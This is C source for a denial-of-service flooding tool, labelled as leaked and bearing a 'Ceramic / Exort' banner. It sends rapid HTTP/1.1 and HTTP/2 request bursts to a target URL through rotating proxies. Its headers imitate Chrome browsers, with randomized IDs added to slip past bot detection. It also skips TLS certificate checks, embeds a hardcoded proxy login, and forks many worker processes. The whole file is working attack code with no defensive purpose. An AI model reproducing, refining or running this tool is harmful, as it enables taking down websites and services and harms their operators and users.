// DECOMPILED AND LEAKED BY @m85xploitGOD/@goflooder/@m85301

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <signal.h>
#include <assert.h>
#include <time.h>
#include <alloca.h>
#include <getopt.h>
#include <sys/epoll.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/prctl.h>
#include <openssl/ssl.h>
#include <nghttp2/nghttp2.h>

typedef enum {
    BROTLI_DECODER_RESULT_ERROR = 0,
    BROTLI_DECODER_RESULT_SUCCESS = 1,
    BROTLI_DECODER_RESULT_NEEDS_MORE_OUTPUT = 2
} BrotliDecoderResult;
extern BrotliDecoderResult BrotliDecoderDecompress(size_t encoded_size,
                                                   const uint8_t *encoded_buffer,
                                                   size_t *decoded_size,
                                                   uint8_t *decoded_buffer);

extern int SSL_CTX_add_cert_compression_alg(SSL_CTX *ctx, uint16_t alg,
                                            char *(*compress)(SSL *, const unsigned char *, size_t, unsigned char **, size_t *),
                                            int (*decompress)(SSL *, unsigned char **, size_t *, const unsigned char *, size_t))
    __attribute__((weak));

static char   g_scheme[8];        
static char   g_host[0x40];       
static char   g_path[0x100];      
static int    g_port;             
static int    g_connections;      
static double g_rate;             
static int    g_threads;          
static int    g_multiplier;       
static int    g_sleep_sec;        
static int    g_version;          
static char   g_method[0x40];     
static int    g_proxy_count;      
static void **g_proxies;          
static char   g_cookie[0x400];    
static char   g_key[0x800];       
static char  *g_h1_req;           
static void  *g_buf;              
static SSL_CTX *g_ssl_ctx;        

typedef struct {
    uint16_t sin_family;   
    uint16_t sin_port;     
    uint32_t sin_addr;     
    uint32_t pad;          
    char    *user;         
    char    *pass;         
} proxy_t;

typedef struct conn {
    int      efd;          
    int      fd;           
    int      dead;         
    int      tls_state;    
    int      h2_state;     
    char     pad[4];
    long     created;      
    long     last_send;    
    uint32_t stream_id;    
    uint32_t req_count;    
    char     pad2[0x14];
    SSL     *ssl;          
    nghttp2_hd_deflater *deflater; 
    void   (*callback)(struct conn *, int, long); 
    char     pad3[0x10c];
    struct sockaddr_in *sa;
} conn_t;

static long now_us(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000000L + ts.tv_nsec / 1000L;
}

static void fd_modify(conn_t *c, int op, int events)
{
    struct epoll_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.events = events | EPOLLRDHUP;
    ev.data.ptr = c;
    if (epoll_ctl(c->efd, op, c->fd, &ev) != 0)
        assert(!"epoll_ctl(conn->efd, op, conn->fd, &ev) == 0");
}

static int conn_recv(conn_t *c, void *buf, int len)
{
    if (c->ssl)
        return SSL_read(c->ssl, buf, len);          
    return recv(c->fd, buf, len, 0);
}

static int conn_send(conn_t *c, const void *buf, int len)
{
    if (c->ssl)
        return SSL_write(c->ssl, buf, len);         
    return send(c->fd, buf, len, 0);
}

__attribute__((unused))
static char *rand_expand(const char *s)
{
    static const char MACRO[] = "%RAND%";
    int count = 0;
    for (const char *p = strstr(s, MACRO); p; p = strstr(p + 6, MACRO))
        count++;

    char *out = malloc(strlen(s) + 1 - count);
    if (!out)
        return NULL;

    char *d = out;
    const char *p = s;
    const char *m;
    while ((m = strstr(p, MACRO)) != NULL) {
        size_t prefix = (size_t)(m - p);
        if (prefix) {
            memcpy(d, p, prefix);
            d += prefix;
        }
        for (int i = 0; i < 5; i++)
            *d++ = (char)('A' + rand() % 26);
        p = m + 6;
    }
    strcpy(d, p);
    return out;
}

static void nv_init(nghttp2_nv *nv, char *name, char *value)
{
    nv->name = (uint8_t *)name;
    nv->namelen = strlen(name);
    nv->value = (uint8_t *)value;
    nv->valuelen = strlen(value);
    nv->flags = NGHTTP2_NV_FLAG_NO_COPY_NAME | NGHTTP2_NV_FLAG_NO_COPY_VALUE;
}

static size_t hpack_encode(nghttp2_hd_deflater *deflater, nghttp2_nv *nva,
                           size_t nvlen, uint8_t **out)
{
    size_t buflen = nghttp2_hd_deflate_bound(deflater, nva, nvlen);
    uint8_t *buf = malloc(buflen);
    if (!buf) {
        fwrite("Memory allocation failed\n", 1,
               sizeof("Memory allocation failed\n") - 1, stderr);
        exit(1);
    }
    ssize_t r = nghttp2_hd_deflate_hd(deflater, buf, buflen, nva, nvlen);
    if (r < 0) {
        fprintf(stderr, "nghttp2_hd_deflate_hd() failed with error: %s\n",
                nghttp2_strerror((int)r));
        free(buf);
        exit(1);
    }
    *out = buf;
    return (size_t)r;
}

static void h2_flood(conn_t *c, int events, long now);

static void h1_send(conn_t *c, int events, long now)
{
    char buf[0x100];

    if (events & EPOLLIN) {
        if (c->ssl)
            SSL_read(c->ssl, buf, 0x100);
        else
            recv(c->fd, buf, 0x100, 0);
        
        struct epoll_event ev;
        memset(&ev, 0, sizeof(ev));
        ev.events = 0x2004;
        ev.data.ptr = c;
        if (epoll_ctl(c->efd, EPOLL_CTL_MOD, c->fd, &ev) != 0)
            assert(!"epoll_ctl(conn->efd, op, conn->fd, &ev) == 0");
    }

    if (events & EPOLLOUT) {
        double interval = 1000000.0 / g_rate;
        long t = now_us();
        double elapsed;
        long diff = t - c->last_send;
        if (diff >= 0)
            elapsed = (double)diff;
        else
            elapsed = (double)(-((-diff) >> 1)) * 2.0; 
        if (elapsed < interval)
            return;
        if (g_multiplier <= 0)
            return;

        for (int i = 0; i < g_multiplier; i++) {
            conn_send(c, g_h1_req, (int)strlen(g_h1_req));
            c->last_send = now;
        }
    }
}

static int brotli_decompress_cb(SSL *s, unsigned char **out, size_t *outlen,
                                const unsigned char *in, size_t inlen)
{
    (void)s;
    size_t decoded_size = inlen * 4 + 64;
    uint8_t *tmp = malloc(decoded_size);
    if (!tmp)
        return 0;
    if (BrotliDecoderDecompress(inlen, in, &decoded_size, tmp) !=
        BROTLI_DECODER_RESULT_SUCCESS) {
        free(tmp);
        return 0;
    }
    *out = tmp;
    *outlen = decoded_size;
    return 1;
}

static int cert_verify_cb(X509_STORE_CTX *ctx, void *arg)
{
    (void)ctx; (void)arg;
    assert(ctx != NULL);
    return 1;
}

static void tls_connect_cb(conn_t *c, int events, long now)
{
    if (c->tls_state == 0) {
        c->tls_state = 1;
        c->ssl = SSL_new(g_ssl_ctx);
        

        SSL_set_cipher_list(c->ssl,
            "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
            "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:"
            "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:"
            "ECDHE-RSA-AES128-SHA:ECDHE-RSA-AES256-SHA:"
            "AES128-GCM-SHA256:AES256-GCM-SHA384:"
            "AES128-SHA:AES256-SHA");
        SSL_set_alpn_protos(c->ssl, (const unsigned char *)"\x02h2\x08http/1.1", 12);
        SSL_set_tlsext_host_name(c->ssl, g_host);
        SSL_set_fd(c->ssl, c->fd);
    }

    int r = SSL_connect(c->ssl);
    if (r == 1) {
        const unsigned char *alpn = NULL;
        unsigned int alpnlen = 0;
        SSL_get0_alpn_selected(c->ssl, &alpn, &alpnlen);
        if (alpnlen == 8 && memcmp(alpn, "http/1.1", 8) == 0) {
            c->callback  = h1_send;
            c->tls_state = 0;
            h1_send(c, 4, now);
        } else {
            c->callback  = h2_flood;
            c->tls_state = 0;
            h2_flood(c, 4, now);
        }
    }
    
}

static void connect_cb(conn_t *c, int events, long now)
{
    char buf[0x200];

    if (events & EPOLLOUT) {
        if (c->tls_state == 0)
            c->tls_state = 1;
        memset(buf, 0, 0x200);
        proxy_t *px = (proxy_t *)c->sa;
        (void)px;
        int len = sprintf(buf,
            "CONNECT %s:%d HTTP/1.1\r\n"
            "Host: %s:%d\r\n"
            "Connection: keep-alive\r\n"
            "Proxy-Authorization: Basic cmFwaWQzYWt3aDo2b2E4cXJpZG1jMmNueXJz\r\n"
            "User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36\r\n\r\n",
            g_host, g_port, g_host, g_port);
        conn_send(c, buf, len);
        
        struct epoll_event ev;
        memset(&ev, 0, sizeof(ev));
        ev.events = 0x2001;
        ev.data.ptr = c;
        if (epoll_ctl(c->efd, EPOLL_CTL_MOD, c->fd, &ev) != 0)
            assert(!"epoll_ctl(conn->efd, op, conn->fd, &ev) == 0");
    }

    if (events & EPOLLIN) {
        conn_recv(c, buf, 0x100);                 
        if (memcmp(g_scheme, "https", 5) == 0) {
            c->callback  = tls_connect_cb;
            c->tls_state = 0;
            tls_connect_cb(c, 4, now);
        } else {
            c->callback  = h2_flood;
            c->tls_state = 0;
            h2_flood(c, 4, now);
        }
        c->last_send = now + 1000000;
    }
}

static void connect_one(int epfd, proxy_t *sa, conn_t *c, long now)
{
    if (c->fd != 0) {
        if (c->deflater)
            nghttp2_hd_deflate_del(c->deflater);
        if (c->ssl)
            SSL_free(c->ssl);                     
        close(c->fd);
    }
    memset(c, 0, sizeof(*c));
    c->efd = epfd;
    c->fd  = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK, 0);
    if (c->fd <= 0)
        exit(0);
    c->created = now;
    c->sa      = (struct sockaddr_in *)sa;

    if (connect(c->fd, (struct sockaddr *)sa, sizeof(struct sockaddr_in)) == -1) {
        if (errno != EINPROGRESS)
            exit(0);
    }
    fd_modify(c, EPOLL_CTL_ADD, 0x40000004);      
}

static const char *SEC_CH_UA_VARIANTS[3] = {
    "\"Chromium\";v=\"134\", \"Not:A-Brand\";v=\"24\", \"Google Chrome\";v=\"134\"",
    "\"Google Chrome\";v=\"135\", \"Not-A.Brand\";v=\"8\", \"Chromium\";v=\"135\"",
    "\"Chromium\";v=\"136\", \"Google Chrome\";v=\"136\", \"Not.A/Brand\";v=\"99\"",
};

static void h2_flood(conn_t *c, int events, long now)
{
    uint8_t buf[0x1000];

    if (c->h2_state != 1) {
        
        c->h2_state = 1;
        int rv = nghttp2_hd_deflate_new(&c->deflater, 0x1000);
        if (rv != 0) {
            fprintf(stderr, "nghttp2_hd_deflate_init failed with error: %s\n",
                    nghttp2_strerror(rv));
            exit(1);
        }

        memset(buf, 0, 0x100);
        memcpy(buf, "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n", 24);
        size_t off = 24;

        uint8_t fhdr[9];
        uint32_t hdr, sid0 = 0, inc;

        
        uint8_t settings[24];
        size_t nset = 0;
        const struct { uint16_t id; uint32_t val; } kv[] = {
            { 1, 0x10000 }, { 2, 0 }, { 4, 0x600000 }, { 6, 0x40000 },
        };
        for (size_t i = 0; i < 4; i++) {
            uint16_t id = htons(kv[i].id);
            uint32_t v  = htonl(kv[i].val);
            memcpy(settings + nset, &id, 2);
            memcpy(settings + nset + 2, &v, 4);
            nset += 6;
        }
        hdr = htonl((uint32_t)((nset << 8) | 4));
        memcpy(fhdr, &hdr, 4);
        fhdr[4] = 0;
        memcpy(fhdr + 5, &sid0, 4);
        memcpy(buf + off, fhdr, 9);          off += 9;
        memcpy(buf + off, settings, nset);   off += nset;

        
        hdr = htonl((4u << 8) | 8);
        memcpy(fhdr, &hdr, 4);
        fhdr[4] = 0;
        memcpy(fhdr + 5, &sid0, 4);
        inc = htonl(0xef0001);
        memcpy(buf + off, fhdr, 9);          off += 9;
        memcpy(buf + off, &inc, 4);          off += 4;

        if (conn_send(c, buf, (int)off) <= 0)
            puts("some do crrazyn");

        fd_modify(c, EPOLL_CTL_MOD, 0x40000001);
        return;
    }

    
    {
        double interval = 1000000.0 / g_rate;
        long t = now_us();
        if ((double)(t - c->last_send) < interval)
            return;

        srand((unsigned)now_us());
        memset(g_buf, 0, 8);

        
        int ua_ver = 0x86 + rand() % 3;
        char ua[0x100];
        sprintf(ua, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36", ua_ver);
        const char *sec_ch_ua = SEC_CH_UA_VARIANTS[ua_ver - 0x86];

        
        static const char HEX[] = "0123456789abcdef";
        char id1[33], id2[33], id3[33], id4[33];
        char *ids[4] = { id1, id2, id3, id4 };
        for (int k = 0; k < 4; k++) {
            for (int i = 0; i < 32; i++)
                ids[k][i] = HEX[rand() & 0xf];
            ids[k][32] = '\0';
        }

        size_t g_off = 0;

        for (int r = 0; r < g_multiplier; r++) {
            uint8_t fbuf[0xfa0];                       
            memset(fbuf + 5, 0, 0xf9b);
            fbuf[0] = 0x80;                            
            fbuf[1] = 0; fbuf[2] = 0; fbuf[3] = 0;
            fbuf[4] = 0xff;                            

            nghttp2_nv nva[24];
            int nvlen = 0;
#define NV(n, v) nv_init(&nva[nvlen++], (n), (v))
            NV(":method",            "GET");
            NV(":authority",         g_host);
            NV(":scheme",            "https");
            NV(":path",              g_path);
            NV("sec-ch-ua",          (char *)sec_ch_ua);
            NV("sec-ch-ua-mobile",   "?0");
            NV("sec-ch-ua-platform", "\"Windows\"");
            NV("upgrade-insecure-requests", "1");
            NV("user-agent",  ua);
            NV("accept",      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7");
            NV("sec-fetch-site",  "none");
            NV("sec-fetch-mode",  "navigate");
            NV("sec-fetch-user",  "?1");
            NV("sec-fetch-dest",  "document");
            NV("accept-encoding", "gzip, deflate, br, zstd");
            NV("accept-language", "ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7");
            NV("priority",        "u=0, i");
            if (strlen(g_cookie) > 4)
                NV("cookie", g_cookie);
            
            if (rand() & 1)
                NV("x-unique-id",       id1);
            if (rand() & 1)
                NV("x-device-id",       id2);
            if (rand() & 1)
                NV("x-correlation-id",  id3);
            if (rand() & 1)
                NV("x-client-trace-id", id4);
#undef NV

            uint8_t *hpack = NULL;
            size_t hlen = hpack_encode(c->deflater, nva, (size_t)nvlen, &hpack);
            memcpy(fbuf + 5, hpack, hlen);
            free(hpack);

            size_t total = hlen + 5;                   

            uint32_t hdr = htonl((uint32_t)((total << 8) | 1));
            uint32_t sid = htonl(c->stream_id * 2 + 1);
            memcpy(g_buf + g_off, &hdr, 4);
            ((uint8_t *)g_buf)[g_off + 4] = 0x25;      
            memcpy(g_buf + g_off + 5, &sid, 4);
            memcpy(g_buf + g_off + 9, fbuf, total);
            g_off += 9 + total;

            c->stream_id++;
            c->req_count++;
        }

        if (conn_send(c, g_buf, (int)g_off) <= 0)
            puts("some do crrazyn");
        fd_modify(c, EPOLL_CTL_MOD, 0x40000001);
        c->last_send = now;
    }
}

static void url_copy(char *dst, size_t cap, const char *src, size_t len)
{
    if (len >= cap)
        len = cap - 1;
    memcpy(dst, src, len);
    dst[len] = '\0';
}

static int parse_url(const char *url)
{
    const char *p = url;

    
    const char *colon = strstr(p, "://");
    if (!colon)
        return 1;
    url_copy(g_scheme, sizeof(g_scheme), p, (size_t)(colon - p));
    p = colon + 3;

    
    const char *at = strrchr(p, '@');
    if (at)
        p = at + 1;

    
    const char *slash = strchr(p, '/');
    const char *pend  = slash ? slash : p + strlen(p);
    const char *auth  = p;

    
    g_port = (strcmp(g_scheme, "http") == 0) ? 80 : 443;
    const char *pcolon = NULL;
    for (const char *q = auth; q < pend; q++) {
        if (*q == ':') {
            const char *r = q + 1;
            int ok = 1;
            for (; r < pend; r++) {
                if (*r < '0' || *r > '9') { ok = 0; break; }
            }
            if (ok) { pcolon = q; break; }
        }
    }
    if (pcolon) {
        url_copy(g_host, sizeof(g_host), auth, (size_t)(pcolon - auth));
        char portbuf[16];
        url_copy(portbuf, sizeof(portbuf), pcolon + 1,
                 (size_t)(pend - (pcolon + 1)));
        g_port = (int)strtol(portbuf, NULL, 10);
    } else {
        url_copy(g_host, sizeof(g_host), auth, (size_t)(pend - auth));
    }

    
    if (slash) {
        url_copy(g_path, sizeof(g_path), slash, (size_t)(strlen(slash)));
    } else {
        strcpy(g_path, "/");
    }
    return 0;
}

static proxy_t *random_proxy(void)
{
    return (proxy_t *)g_proxies[rand() % g_proxy_count];
}

static void worker(void)
{
    signal(SIGPIPE, SIG_IGN);

    int epfd = epoll_create1(0);

    
    SSL_CTX_set_options(g_ssl_ctx, 0x301);             
    SSL_CTX_set_session_cache_mode(g_ssl_ctx, SSL_SESS_CACHE_CLIENT);
    
    SSL_CTX_set_cert_verify_callback(g_ssl_ctx, cert_verify_cb, NULL);
    if (SSL_CTX_add_cert_compression_alg)              
        SSL_CTX_add_cert_compression_alg(g_ssl_ctx, 2 , NULL,
                                         brotli_decompress_cb);
    SSL_CTX_set_cipher_list(g_ssl_ctx,                
        "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
        "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:"
        "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:"
        "ECDHE-RSA-AES128-SHA:ECDHE-RSA-AES256-SHA:"
        "AES128-GCM-SHA256:AES256-GCM-SHA384:"
        "AES128-SHA:AES256-SHA");

    conn_t **conns = calloc(g_connections, sizeof(conn_t *));
    long now = now_us();
    int conn_count = 0;

    
    for (int j = 0; j < 500 && conn_count < g_connections; j++) {
        proxy_t *sa = random_proxy();
        conn_t *c = calloc(1, sizeof(conn_t));         
        c->efd = epfd;
        conns[conn_count++] = c;
        c->fd = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK, 0);
        if (c->fd <= 0)
            exit(0);
        c->created = now;
        c->sa      = (struct sockaddr_in *)sa;
        if (connect(c->fd, (struct sockaddr *)sa, sizeof(struct sockaddr_in)) == -1) {
            if (errno != EINPROGRESS)
                exit(0);
        }
        fd_modify(c, EPOLL_CTL_ADD, 0x40000004);       
    }

    
    for (;;) {
        now = now_us();

        for (int i = 0; i < conn_count; i++) {
            conn_t *c = conns[i];
            if (c->fd == 0)
                continue;

            if (c->callback == h2_flood) {
                double elapsed = (double)(now - c->last_send);
                if (elapsed >= 1000000.0 / g_rate) {
                    
                    struct epoll_event ev;
                    memset(&ev, 0, sizeof(ev));
                    ev.events = 0x2005;
                    ev.data.ptr = c;
                    if (epoll_ctl(c->efd, EPOLL_CTL_MOD, c->fd, &ev) != 0)
                        assert(!"epoll_ctl(conn->efd, op, conn->fd, &ev) == 0");
                    if (c->callback != NULL)
                        continue;
                } else if (c->callback != NULL) {
                    continue;
                }
            }

            if (c->callback != NULL)
                continue;

            
            if ((long)(now - c->created) <= 0x493df)
                continue;
            connect_one(epfd, random_proxy(), c, now);
        }

        struct epoll_event *events =
            alloca(sizeof(struct epoll_event) * (g_connections > 0 ? g_connections : 1));
        int n = epoll_wait(epfd, events, g_connections, 500);   
        for (int i = 0; i < n; i++) {
            conn_t *c = (conn_t *)events[i].data.ptr;
            uint32_t e = events[i].events;

            if ((e & 0x2018) || c->dead) {             
                struct epoll_event ev;
                memset(&ev, 0, sizeof(ev));
                ev.events = 0x2000;
                ev.data.ptr = c;
                if (epoll_ctl(c->efd, EPOLL_CTL_DEL, c->fd, &ev) != 0)
                    assert(!"epoll_ctl(conn->efd, op, conn->fd, &ev) == 0");
                connect_one(epfd, random_proxy(), c, now);
                continue;
            }

            if (c->callback == NULL) {
                c->tls_state = 0;
                c->callback  = connect_cb;
            }
            c->callback(c, (int)e, now);
        }
    }
}

static const char H1_TEMPLATE[] =
    "%s %s HTTP/1.1\r\n"
    "Host: %s\r\n"
    "Connection: keep-alive\r\n"
    "sec-ch-ua: \"Not(A:Brand\";v=\"99\", \"Google Chrome\";v=\"133\", \"Chromium\";v=\"133\"\r\n"
    "sec-ch-ua-mobile: ?0\r\n"
    "sec-ch-ua-platform: \"Windows\"\r\n"
    "Upgrade-Insecure-Requests: 1\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36\r\n"
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7\r\n"
    "Sec-Fetch-Site: none\r\n"
    "Sec-Fetch-Mode: navigate\r\n"
    "Sec-Fetch-User: ?1\r\n"
    "Sec-Fetch-Dest: document\r\n"
    "Accept-Encoding: gzip, deflate, br, zstd\r\n"
    "Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7\r\n"
    "\r\n";

static void add_proxy_from_line(char *line)
{
    g_proxies = realloc(g_proxies, (g_proxy_count + 1) * sizeof(proxy_t *));
    proxy_t *p = malloc(sizeof(proxy_t));              
    if (!p) {
        fwrite("Memory allocation for proxy failed\n", 1,
               sizeof("Memory allocation for proxy failed\n") - 1, stderr);
        exit(1);
    }
    memset(p, 0, sizeof(*p));
    g_proxies[g_proxy_count] = p;
    p->sin_family = AF_INET;

    char *ip   = strtok(line, ":");
    char *port = strtok(NULL, ":");
    char *user = strtok(NULL, ":");
    char *pass = strtok(NULL, ":");
    if (!ip || !port)
        return;

    if (user && pass) {
        p->user = strdup(user);
        p->pass = strdup(pass);
    }
    p->sin_addr = inet_addr(ip);
    p->sin_port = htons((uint16_t)strtol(port, NULL, 10));
    g_proxy_count++;
}

int main(int argc, char **argv)
{
    static struct option longopts[] = {
        { "url",         required_argument, NULL, 'u' },
        { "sleep",       required_argument, NULL, 's' },
        { "multiplier",  required_argument, NULL, 'm' },
        { "threads",     required_argument, NULL, 't' },
        { "rate",        required_argument, NULL, 'r' },
        { "proxy",       required_argument, NULL, '0' },
        { "connections", required_argument, NULL, 'n' },
        { "cookie",      required_argument, NULL, 'x' },
        { "version",     required_argument, NULL, 'z' },
        { "method",      required_argument, NULL, 'p' },
        { "key",         required_argument, NULL, 'k' },
        { NULL, 0, NULL, 0 }
    };

    strcpy(g_method, "GET");

    int c;
    while ((c = getopt_long(argc, argv, "u:s:m:t:r:0:n:x:z:p:k:", longopts, NULL)) != -1) {
        switch (c) {
        case 'u':
            parse_url(optarg);
            break;
        case 't':
            g_threads = (int)strtol(optarg, NULL, 10);
            break;
        case 's':
            g_sleep_sec = (int)strtol(optarg, NULL, 10);
            break;
        case 'r':
            g_rate = strtod(optarg, NULL);
            break;
        case 'n':
            g_connections = (int)strtol(optarg, NULL, 10);
            break;
        case 'm':
            g_multiplier = (int)strtol(optarg, NULL, 10);
            break;
        case 'k':
            sprintf(g_key, "%s", optarg);
            break;
        case 'x':
            strcpy(g_cookie, optarg);
            break;
        case 'z':
            g_version = (int)strtol(optarg, NULL, 10);
            break;
        case 'p':
            sprintf(g_method, "%s", optarg);
            break;
        case '0': {
            FILE *f = fopen(optarg, "r");
            if (!f) {
                
                add_proxy_from_line(optarg);
                break;
            }
            char line[100];
            while (fgets(line, sizeof(line), f))
                add_proxy_from_line(line);
            fclose(f);
            break;
        }
        default:
            break;
        }
    }

    
    g_h1_req = malloc(0x2000);
    snprintf(g_h1_req, 0x2000, H1_TEMPLATE, g_method, g_path, g_host);

    printf("\x1b[1;34m[Ceramic - @quantisation (Goliath)] Exort | Last version [2.1]\n\x1b[0m");
    printf("Host: %s\n", g_host);
    printf("Path: %s\n", g_path);
    printf("Rate: %d\n", (int)g_rate);                 

    g_buf = malloc((size_t)g_multiplier * 4000);

    g_ssl_ctx = SSL_CTX_new(SSLv23_client_method());   
    

    SSL_CTX_set_options(g_ssl_ctx,
        SSL_OP_NO_SSLv2 | SSL_OP_NO_SSLv3 |
        SSL_OP_NO_TLSv1 | SSL_OP_NO_TLSv1_1);
    SSL_CTX_set_session_cache_mode(g_ssl_ctx, 1);      

    for (int i = 0; i < g_threads; i++) {
        if (fork() == 0) {
            prctl(PR_SET_PDEATHSIG, 1);                
            worker();
        }
    }

    sleep(g_sleep_sec);
    return 0;
}
